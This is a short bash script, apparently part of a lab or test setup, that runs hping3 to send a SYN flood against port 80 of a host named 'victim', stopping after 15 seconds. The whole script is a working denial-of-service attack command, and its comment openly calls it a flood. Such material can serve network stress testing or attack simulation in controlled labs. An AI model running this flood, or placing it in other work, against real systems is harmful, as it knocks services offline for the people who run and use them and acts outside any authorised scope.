#!/bin/bash
# SYN flood against the victim's web port -- bounded to 15s via `timeout` so
# it doesn't run forever (hping3 --flood otherwise never stops on its own).
timeout 15 hping3 -S --flood -p 80 victim || true
